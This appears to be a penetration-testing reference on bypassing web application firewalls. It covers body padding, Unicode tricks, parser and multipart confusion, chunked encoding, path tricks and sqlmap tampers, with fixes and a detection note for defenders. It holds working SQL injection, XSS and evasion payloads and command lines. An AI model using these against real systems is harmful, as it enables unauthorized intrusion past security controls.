# WAF and Filter Bypass Ladders (canonical, cross-surface) — `godmode-waf-bypass`

This is the single canonical copy of transport-level and WAF-parser bypasses for the library. `godmode-sqli`,
`godmode-xss`, `godmode-ssti`, `godmode-parameter-pollution` and others link here instead of keeping their own copy.

Root cause of every ladder below: **the WAF and the application decode, parse, normalize or route the same bytes
differently**, or the WAF never inspects those bytes. Each section gives the defence it defeats, the ladder (try in
order), a safe confirmation, and the fix to hand the WAF owner. Authorized scope only; benign markers only
(`alert(document.domain)`, `version()`, `id`, an OAST callback). Report the bypass **and** the underlying bug.

Safe-confirmation pattern used everywhere: send (1) the clean payload and record the block (status, block-page id),
(2) the mutated payload with the same semantics, (3) a benign control with the same transport mutation. A bypass is
proven only when (2) is allowed **and** the marker executes at the sink, while (3) shows the mutation alone is harmless.

---

## 1. Request-body inspection limits (oversize / padded bodies)

**Defeats:** WAFs that inspect only the first N bytes of a body and pass the rest uninspected (or are configured to).
This is one of the most reliable findings because the limits are documented.

| WAF | Documented body inspection limit | Behaviour past the limit / knob | Source (read 2026-12-31) |
|---|---|---|---|
| Cloudflare managed rules | Enterprise 128 KB; Free 1 MB; other paid plans "lower by default" | Content beyond the limit "may not be fully analyzed"; `http.request.body.truncated` lets a custom rule act on truncated bodies (Enterprise) | Cloudflare docs, WAF managed rules "Maximum body size" |
| Azure Application Gateway WAF | CRS 3.1 and older: 128 KB; CRS 3.2+/DRS: inspection limit configurable up to 2 MB (default 128 KB, min 8 KB) | CRS 3.2+ lets `request_body_inspect_limit_in_kb` be set **below** `max_request_body_size_in_kb`; Detection mode inspects up to the limit and ignores the rest | Microsoft Learn (azure-docs, ms.date 2026-02-25) |
| Azure Front Door WAF | 128 KB request body inspection limit | — | Azure Front Door limits include |
| AWS WAF | ALB default 8 KB (8/16/32/48/64 KB); AppSync fixed 8 KB; CloudFront, API Gateway, Cognito, App Runner, Verified Access default 16 KB, up to 64 KB | only the first N bytes are forwarded to AWS WAF; each rule's oversize handling (Continue / Match / No match) decides the rest; no body inspection for gRPC | AWS WAF Developer Guide, body inspection size limits |
| Google Cloud Armor | up to 64 kB of the request body, configurable | preconfigured rules include `json-sqli-canary` / CRS `942550` for JSON-based SQLi | Cloud Armor preconfigured WAF rules overview |
| Akamai App & API Protector | default 8 KB; options 8, 16, 32 KB | `request_body_inspection_limit` per configuration, overridable per policy | Akamai TechDocs, request body settings |

Ladder:
```text
1. Find the limit: send the same blocked payload after 1 KB, 8 KB, 16 KB, 64 KB, 128 KB, 1 MB of inert padding.
   The first size where the block disappears is the inspection window (attribute it, do not guess).
2. Padding must be inert for the app:  JSON  {"pad":"AAAA...","q":"<payload>"}
                                        form  pad=AAAA...&q=<payload>
                                        multipart: a first part of filler, payload in a later part
3. Check the app still accepts the size (some apps cap bodies too; a 413 from the origin ends the ladder).
4. Same idea for headers and cookies: count/size caps (Cloudflare http.request.headers.truncated).
```
Safe confirmation: padded benign request allowed; padded payload executes the marker; unpadded payload blocked.
Fix for the WAF owner: block or challenge truncated bodies (Cloudflare `http.request.body.truncated`, AWS oversize
handling = Match/Block), set Azure inspection limit = max body size, raise the limit to the app's real maximum, and
enforce a body-size cap at the edge that matches what the WAF can inspect.

## 2. Unicode normalization and code-point tricks

**Defeats:** signatures evaluated on the raw string when the application later normalizes (NFKC/NFKD), case-folds,
best-fit-maps, or truncates code points to bytes.

```text
Fullwidth / compatibility forms    ＜script＞ (U+FF1C/U+FF1E)   ＇ (U+FF07)   ｓｅｌｅｃｔ   → NFKC → ASCII
Ligatures / compatibility letters  ﬁ → fi, ℡ → TEL, ⓐ → a   (NFKC)
Case-folding expansion             ß → SS (upper), İ (U+0130) → i̇ (lower)     changes length and matching
Unicode overflow (Heyes, 2025-01-28) a character stored in one byte keeps only its low byte: U+4E41 → 'A', U+4E3C → '<'
                                   (mod 256); JS String.fromCharCode wraps above 0xFFFF (0x1003C → '<')
Windows best-fit (WorstFit)        U+FF02 → " and similar when a wide string is converted to the ANSI code page
```
Discovery tools (do not guess which normalization the app applies — measure it):
```bash
recollapse -m 3 -e 1 "<script>"          # mode 3 = normalization variants, URL-encoded output (REcollapse)
recollapse -nt                           # print the normalization table used
# Shazzer (shazzer.co.uk): browser-side character behaviour; ActiveScan++ 2.0.3 flags Unicode processing issues
```
Ladder: (1) send one fullwidth character (`＇` or `＜`) and see whether the response or error shows its ASCII form,
(2) map which characters normalize (REcollapse output into Intruder), (3) rebuild the payload from the normalizing
characters only, (4) confirm the marker executes.
Research: Ryan and Isabella Barnett, "Lost in Translation: Exploiting Unicode Normalization" (Black Hat USA 2025;
#4 of PortSwigger Top 10 2025): CWE-180 "validate before canonicalize", plus confusables, NFKC/NFKD compatibility
forms, Windows best-fit, case mapping, combining marks, overlong UTF-8, truncation and accent/case-insensitive
database collations. Fix: normalize (NFKC) **before** the WAF inspects and before validation, or reject
non-ASCII where the field never needs it; keep one normalization step, in one place.

## 3. Parser differentials (structured bodies, URLs, headers)

**Defeats:** a WAF whose JSON / multipart / XML / URL parser disagrees with the application's.

```text
JSON     duplicate keys {"q":"ok","q":"<payload>"}  (first-wins WAF vs last-wins app, or the reverse)
         comments / trailing commas / NaN where the app parser is lenient
         deep nesting past the WAF's depth limit;  unicode escapes "\u0055NION" decoded by the app only
         top-level array or scalar body when the WAF expects an object
Multipart  see section 6
XML      encoding declaration mismatch (UTF-16 body, UTF-8 assumption), CDATA, entities the WAF does not expand
URL      ; path parameters, encoded / in path, backslash, duplicate ? or #  (section 8)
```
Method: joernchen, "Parser Differentials: When Interpretation Becomes a Vulnerability" (2025, #10 of PortSwigger
Top 10 2025): enumerate the parsers each component uses, feed both the same ambiguous input, and look for divergent
results. WAFFLED (arXiv 2503.10846, 2025) automated this against AWS, Azure, Cloud Armor, Cloudflare and ModSecurity.
Fix: RFC-strict parsing at the edge, reject ambiguous input (duplicate keys, duplicate parameters, invalid
encodings), and share the parser or canonical form between WAF and app.

## 4. Content-type and charset confusion (documented cases only)

| Case | What happened | Fixed in |
|---|---|---|
| CVE-2022-39955 | Content-Type declaring multiple `charset` names bypassed the CRS charset allow-list; an encoded payload passed CRS and the back-end decoded it | CRS 3.2.2 / 3.3.3 |
| CVE-2022-39956 | Multipart part with an encoding in its Content-Type or deprecated Content-Transfer-Encoding was not decoded or inspected | CRS 3.2.2 / 3.3.3 + ModSecurity 2.9.6 / 3.0.8 |
| CVE-2022-48279 | ModSecurity multipart parsing errors let requests bypass the WAF | ModSecurity 2.9.6 / 3.0.8 |
| CVE-2023-38199 | Multiple `Content-Type` headers not detected; back-end used only the last one ("Content-Type confusion") | CRS after 3.3.4 |
| CVE-2026-21876 | Rule 922110 checked only the last multipart part's charset; a malicious charset in an earlier part was missed | CRS 4.22.0 / 3.3.8 |
| CVE-2025-27110 | libmodsecurity 3.0.13 did not decode HTML entities with leading zeros | ModSecurity 3.0.14 |

Ladder: (1) duplicate `Content-Type` header, (2) `charset` the app honours but the WAF does not decode (only where the
framework supports it), (3) flip the body type the WAF models (form ↔ JSON ↔ XML ↔ multipart) while the app's binder
still accepts it, (4) per-part `Content-Type: ...; charset=` in multipart.
Fix: allow-list one Content-Type per endpoint, reject duplicate Content-Type headers and unknown charsets, keep CRS
and ModSecurity current (the CVEs above).

## 5. JSON inside SQL (Claroty Team82, 2022)

**Defeats:** SQL signatures that do not understand database JSON syntax. Use a JSON expression as the always-true
term in place of `1=1`:

```sql
' OR '{"b":2}'::jsonb <@ '{"a":1, "b":2}'::jsonb-- -                          -- PostgreSQL
' OR '{"a":2,"c":[4,5,{"f":7}]}' -> '$.c[2].f' = 7-- -                       -- SQLite
' OR JSON_EXTRACT('{"id": 14, "name": "Aztalan"}', '$.name') = 'Aztalan'-- -  -- MySQL
```
Status: Palo Alto, F5, AWS, Cloudflare and Imperva added JSON syntax parsing after the 2022 disclosure. Still test
self-hosted and other WAFs and older CRS rule sets. PostgreSQL `?` operators collide with driver placeholders (PDO,
JDBC); prefer `<@`/`@>`. Fix: update signatures with JSON operator coverage; parameterize the query (the real fix).

## 6. Multipart boundary and filename parsing

```text
duplicate boundary= in Content-Type          boundary=a; boundary=b       (WAF and app pick different ones)
quoted vs unquoted boundary                   boundary="a b"
whitespace/case in part headers               Content-Disposition: form-data; NAME="q"
duplicate name / filename parameters          name="q"; name="safe"   filename="a.png"; filename="a.php"
RFC 2231 / 5987 encoded filename              filename*=UTF-8''a%2Ephp      (app decodes, WAF reads filename=)
missing final boundary / extra CRLF / LF-only line endings
part with Content-Transfer-Encoding: base64   (CVE-2022-39956 class)
```
Confirm each variant first with a benign value to see which copy the app uses, then place the payload there.
Fix: strict multipart parser at the edge that rejects duplicate parameters, ambiguous boundaries and encoded parts.
Vercel WAF case (Hacktron, 2026-05-04, paid bypasses): `boundary=y; boundary=x` (WAF used the last, busboy the
first), a part declaring `charset=utf16le` so the blocked string was UTF-16LE on the wire, a duplicate per-part
Content-Type (`utf16le` then `utf8`), a fake terminator `--y-- ` with a trailing space before the real parts, and a
non-UTF-8 byte in a header parameter that made the WAF fail open. Duplicate `filename=` in one Content-Disposition:
@hapi/content < 6.0.2 kept the last one (CVE-2026-44974).
Upload-specific filename tricks are in `godmode-file-upload`.

## 7. Transport: chunked and HTTP/2

```http
POST /search HTTP/1.1
Host: t.example
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

3
q=U
4
NION
7
 SELECT
0

```
Chunk sizes are hex byte counts of each chunk's data (`q=U` = 3, `NION` = 4, ` SELECT` = 7); every line ends CRLF.
Only works where the WAF inspects chunks without reassembly. HTTP/2: some front ends make the block decision before
the body arrives or translate HTTP/2 to HTTP/1.1 differently from the back end (header names with uppercase, CRLF or
colons inside HTTP/2 header values, pseudo-header handling); see `godmode-request-smuggling` for the desync mechanics
(Kettle, "HTTP/2: The Sequel is Always Worse", 2021). Fix: reassemble and inspect the full body, reject invalid
HTTP/2 header names and values at the edge, and use HTTP/2 end to end where possible.

## 8. Path normalization (route and path-rule bypass)

| Defeats | Variant | Where it is documented |
|---|---|---|
| path rule `/admin` on a Java (Tomcat) back end | `/;/admin`, `/foo/..;/admin`, `/admin;x=1` | Orange Tsai, "Breaking Parser Logic" (Black Hat USA 2018): Tomcat treats `;` as a path parameter and `..;/` as `../` while proxies do not |
| single-decode rule | `/%2561dmin` (double), `/%61dmin`, `%2e%2e%2f` | decode-depth differential |
| path payload in ModSecurity v3 < 3.0.12 | percent-encoded `?` in the path: v3 decoded before splitting path and query | CVE-2024-1019 |
| exact-match allowlist | trailing `/`, `//admin`, `/admin/.`, case `/ADMIN` (IIS), `/admin%20` | server-specific |
| path-exempted routes | Cloudflare disabled WAF features on `/.well-known/acme-challenge/<token>` when the token matched any active challenge, not one for that hostname, so requests reached the origin unfiltered (reported by FearsOff, fixed 2025-10-27, disclosed January 2026) | The Register 2026-01-20 |

Fix: normalize the path once at the edge (decode, resolve dot segments, strip or reject `;` parameters) and match
rules on the normalized path; never exempt a path prefix from inspection without an exact-match token check.

## 9. Method override and verb tampering

```text
X-HTTP-Method-Override: PUT       X-HTTP-Method: DELETE       X-Method-Override: PATCH
_method=PUT (form field, Rails/Laravel/Symfony)      HEAD instead of GET (frameworks route HEAD to GET handlers)
lowercase or unknown verb (GETS) where the WAF scopes rules by method and the server falls back
```
Defeats rules scoped to a method. Confirm with a harmless state read before any state-changing verb. Fix: disable
override headers unless required and apply rules to the effective method.

## 10. Case, comments, whitespace and keyword tricks (SQL/XSS/command)

```text
case         UnIoN SeLeCt     <ScRiPt>
comments     UN/**/ION   /*!50000UNION*/ (MySQL versioned)   SELECT/*x*/1
whitespace   %09 %0a %0b %0c %0d %a0 /**/ ( )  e.g. 'OR(1)=(1)
one-pass strip   UNIOUNIONN SELSELECTECT
MySQL scientific notation (GoSecure 2021, AWS WAF):  ORD 1.e(MID((CURRENT_USER 1.e( 1.e) ...   (sqlmap tamper scientific)
too many parameters for a Lua-Nginx WAF (> 100 params, sqlmap tamper luanginx)
```
Full per-context sets: [arsenal.md](arsenal.md) sections 2-5.

## 11. sqlmap tamper selection (by observed block)

```bash
sqlmap -r req.txt --list-tampers
# spaces blocked      : space2comment, space2dash, space2mysqlblank, space2morehash
# keywords blocked    : randomcase, versionedkeywords, versionedmorekeywords, halfversionedmorekeywords (MySQL)
# = or quotes blocked : between, equaltolike, apostrophemask, charencode, charunicodeencode, chardoubleencode
# ModSecurity/CRS     : modsecurityversioned, modsecurityzeroversioned
# AWS WAF (MySQL)     : scientific            Lua-Nginx WAF : luanginx
# SLEEP blocked       : sleep2getlock (MySQL)
sqlmap -r req.txt --tamper=space2comment,between,randomcase --random-agent
```
All names above exist in sqlmap 1.10 (`tamper/` directory, checked 2026-12-31).

## 12. Parameter pollution (delivery)

Split a signature across duplicate parameters where the back end joins them (ASP.NET comma-join, Node array
stringified) or where WAF and app pick different copies. Ethiack (2025-08-04) measured 17 WAF configurations: the
plain `q=';alert(1),'` passed 17.6%, the line-break split `q=1'%0aasd=window&q=def="al"+"ert"&q=asd[def](1)+'`
passed 70.6%. Validated joined shapes and the per-framework table: `godmode-parameter-pollution`.

## 13. Go around it: origin IP

```bash
# passive only: crt.sh, Censys/Shodan certificate CN, historical DNS, MX/SPF, favicon hash, staging hosts off the CDN
curl -s --resolve t.example:443:<origin-ip> https://t.example/            # one benign request to prove reachability
```
Confirm the origin IP is in scope first. Fix: allow only CDN egress ranges at the origin and require a secret header
or mTLS (authenticated origin pulls); rotate an IP that leaked.

## 14. TLS and HTTP client fingerprints (context, not a payload bypass)

WAF and bot-management layers score the TLS ClientHello (JA3/JA4), HTTP/2 settings and header order. A scripted
client is often challenged before any payload rule runs, which looks like "everything is blocked". The right move in
a test is to recognise this (challenge page, `cf-mitigated`, bot score headers) and coordinate with the program: ask
for an allow-listed test identity, a header, or testing from a browser-driven client (Burp's browser). Do not treat
fingerprint spoofing as the finding; the finding is the payload reaching the sink. FoxIO's JA4+ suite documents the
fingerprints (JA4, JA4H, JA4T).

---

## Detection note (for the report)

Tells: bursts of near-identical requests with incremental encoding or casing changes; oversized bodies with a small
tail; `http.request.body.truncated` true; duplicate Content-Type headers, parameters or JSON keys; multipart with
duplicate boundary or name parameters; fullwidth or other non-ASCII characters in fields that are ASCII-only;
`;` and `..;` in paths; method-override headers; direct-to-origin traffic from outside CDN ranges. Name the precise
WAF↔app disagreement in the report; the remediation is shared canonicalization, full inspection or rejection of what
cannot be inspected, origin lock-down, and the fix for the underlying vulnerability.
